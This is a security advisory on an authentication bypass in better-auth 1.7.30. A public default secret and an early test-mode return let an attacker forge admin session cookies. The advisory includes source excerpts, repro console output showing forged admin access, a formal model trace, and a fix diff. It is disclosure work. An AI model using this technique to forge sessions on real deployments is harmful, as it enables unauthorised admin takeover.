# Better Auth 1.7.30 accepts its public default secret in production and lets anyone forge an admin session

`better-auth@1.7.30` falls back to the public constant `DEFAULT_SECRET = "better-auth-secret-12345678901234567890"` when no secret is configured. A production default-secret check exists, but `isTest()` returns before it, and `TEST` is truthy for any non-empty value other than `"false"`. When `NODE_ENV` is unset, the package also treats the process as non-production. Stateless deployments auto-enable a JWE cookie cache keyed by that same public secret, so an unauthenticated attacker can forge a signed session cookie and cached `role: "admin"` user without any database lookup.

## The bug

The public constant is `better-auth/dist/utils/constants.mjs:2`. The constructor falls back to it and calls `validateSecret` (`better-auth/dist/context/create-context.mjs:70-82`):

```js
const legacySecret = options.secret || env.BETTER_AUTH_SECRET || env.AUTH_SECRET || "";
...
secret = legacySecret || "better-auth-secret-12345678901234567890";
validateSecret(secret, logger);
```

`validateSecret` returns early when `isTest()` is true, before rejecting the default secret in production (`better-auth/dist/context/create-context.mjs:39-42`):

```js
function validateSecret(secret, logger) {
	const isDefaultSecret = secret === DEFAULT_SECRET;
	if (isTest()) return;
	if (isDefaultSecret && isProduction) throw new BetterAuthError(...);
```

The environment checks define `isProduction` as `NODE_ENV === "production"` and `isTest()` as `NODE_ENV === "test" || toBoolean(env.TEST)` (`@better-auth/core/dist/env/env-impl.mjs:28-37`). `toBoolean` returns `true` for every truthy value except the string `"false"`, so `NODE_ENV=production TEST=1` bypasses the guard. When `NODE_ENV` is unset, such as a plain `node server.js` deployment, `isProduction` is false and the default secret is accepted without test mode.

For stateless applications, `createAuthContext` enables a JWE cookie cache automatically (`better-auth/dist/context/create-context.mjs:48-54`):

```js
const isStateful = hasServerSessionStore(options);
if (!isStateful) options = defu(options, { session: { cookieCache: {
	enabled: true,
	strategy: "jwe",
	refreshCache: true,
	maxAge: options.session?.expiresIn || 604800
} } });
```

The JWE `session_data` cookie is encrypted with the secret (`better-auth/dist/cookies/index.mjs:102`), and the `session_token` cookie is HMAC-signed with the same secret (`better-auth/dist/cookies/index.mjs:174`; key derivation at `better-auth/dist/crypto/jwt.mjs:83-84`). With cookie caching enabled, the cached session and user are trusted when both cookies verify. The repro forges both cookies offline from the public constant and sends them to an admin-only route on a non-loopback listener `172.31.2.11:33220`:

```console
$ BETTER_AUTH_NODE_MODULES=…/node_modules node audit/repro/better-auth-default-secret-takeover.mjs
[production-with-TEST] READY {"listening":"http://172.31.2.11:33220","node_env":"production","test_env":"1","secret_env":null}
[production-with-TEST] noCookieStatus=401 body={"error":"unauthenticated"}
[production-with-TEST] forgedUserStatus=403 body={"error":"forbidden","email":"forged-user@evil.test","role":"user"}
[production-with-TEST] forgedAdminStatus=200 body={"ok":true,"secret":"ADMIN-ONLY-SECRET-42","user":{"id":"forged-user-id","createdAt":"2026-12-18T18:46:37.871Z","updatedAt":"2026-12-18T18:46:37.871Z","email":"forged-admin@evil.test","emailVerified":true,"name":"Forged admin","image":null,"role":"admin","banned":false,"banReason":null,"banExpires":null}}
[production-with-TEST] marker={"email":"forged-admin@evil.test","role":"admin","sessionId":"forged-session-id"}
[node-env-unset] READY {"listening":"http://172.31.2.11:33221","node_env":null,"test_env":null,"secret_env":null}
[node-env-unset] noCookieStatus=401 body={"error":"unauthenticated"}
[node-env-unset] forgedUserStatus=403 body={"error":"forbidden","email":"forged-user@evil.test","role":"user"}
[node-env-unset] forgedAdminStatus=200 body={"ok":true,"secret":"ADMIN-ONLY-SECRET-42","user":{"id":"forged-user-id","createdAt":"2026-12-18T18:46:38.739Z","updatedAt":"2026-12-18T18:46:38.739Z","email":"forged-admin@evil.test","emailVerified":true,"name":"Forged admin","image":null,"role":"admin","banned":false,"banReason":null,"banExpires":null}}
[node-env-unset] marker={"email":"forged-admin@evil.test","role":"admin","sessionId":"forged-session-id"}
```

`forgedUserStatus=403` is the control: a valid forged user with `role: "user"` reaches the route but is rejected by the admin role check, while `forgedAdminStatus=200` returns the admin-only secret and writes the server-side marker. No signup, database row, or secret was supplied by the attacker.

`better-auth@1.7.30` is the latest npm release as of 2026-12-18 (`OSV` returned zero advisories for `better-auth@1.7.30`). GitHub issue #13477 reports the default secret and was closed as not planned; an upstream fix PR merged and was reverted before publication, and the fallback and early `isTest()` return remain in `1.7.30`. With a plain `NODE_ENV=production` and no truthy `TEST`, the guard does throw, so the bypass needs `NODE_ENV` unset/non-production, a truthy `TEST` value, or a runtime that exposes `NODE_ENV` as a global instead of through `process.env`.

Preconditions: the application omitted `secret`, `BETTER_AUTH_SECRET`, and `AUTH_SECRET` (or configured the default value), and either runs stateless (cookie cache auto-enabled) or explicitly enabled `session.cookieCache`. Without cookie cache, the known default secret still signs session tokens but arbitrary-user forgery requires a matching session row or another secret-signed token. CVSS 3.1 is **9.8** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`): no credentials or user interaction are needed, and the forged admin session grants full access to the application's admin API. It is not 10.0 because the scope is unchanged and no OS command execution was part of the proof.

## The model

A default secret must never authenticate an admin session when no secret was configured. The invariant: an accepted admin session requires a configured secret.

```ts
let serverStarted = false;
let secretConfigured = false;
let defaultSecretUsed = false;
let cookieForged = false;
let adminRouteAccepted = false;

export function startServer(): void {
  if (serverStarted) return;
  serverStarted = true;
  defaultSecretUsed = true;
}

export function forgeAdminCookie(): void {
  if (!defaultSecretUsed || cookieForged) return;
  cookieForged = true;
}

export function requestAdminRoute(): void {
  if (!cookieForged || adminRouteAccepted) return;
  adminRouteAccepted = true;
}

export function adminSessionRequiresConfiguredSecret(): boolean {
  return !adminRouteAccepted || secretConfigured;
}
```

## What TLA-ts found

```text
Error: Invariant adminSessionRequiresConfiguredSecret is violated.

State 1: <Initial predicate>
/\ serverStarted = FALSE
/\ secretConfigured = FALSE
/\ defaultSecretUsed = FALSE
/\ cookieForged = FALSE
/\ adminRouteAccepted = FALSE

State 2: <startServer()>
/\ serverStarted = TRUE
/\ secretConfigured = FALSE
/\ defaultSecretUsed = TRUE
/\ cookieForged = FALSE
/\ adminRouteAccepted = FALSE

State 3: <forgeAdminCookie()>
/\ serverStarted = TRUE
/\ secretConfigured = FALSE
/\ defaultSecretUsed = TRUE
/\ cookieForged = TRUE
/\ adminRouteAccepted = FALSE

State 4: <requestAdminRoute()>
/\ serverStarted = TRUE
/\ secretConfigured = FALSE
/\ defaultSecretUsed = TRUE
/\ cookieForged = TRUE
/\ adminRouteAccepted = TRUE
```

## The fix

Check the production default secret before the test-mode early return, and require an explicit secret for production deployments:

```diff
--- a/better-auth/dist/context/create-context.mjs
+++ b/better-auth/dist/context/create-context.mjs
@@ -39,5 +39,5 @@
 function validateSecret(secret, logger) {
 	const isDefaultSecret = secret === DEFAULT_SECRET;
-	if (isTest()) return;
 	if (isDefaultSecret && isProduction) throw new BetterAuthError("You are using the default secret. Please set `BETTER_AUTH_SECRET` in your environment variables or pass `secret` in your auth config.");
+	if (isTest()) return;
 	if (!secret) throw new BetterAuthError("BETTER_AUTH_SECRET is missing. Set it in your environment or pass `secret` to betterAuth({ secret }).");
```

Production deployments should also set `NODE_ENV=production` (or configure an explicit `BETTER_AUTH_SECRET`) so the default fallback is never used.
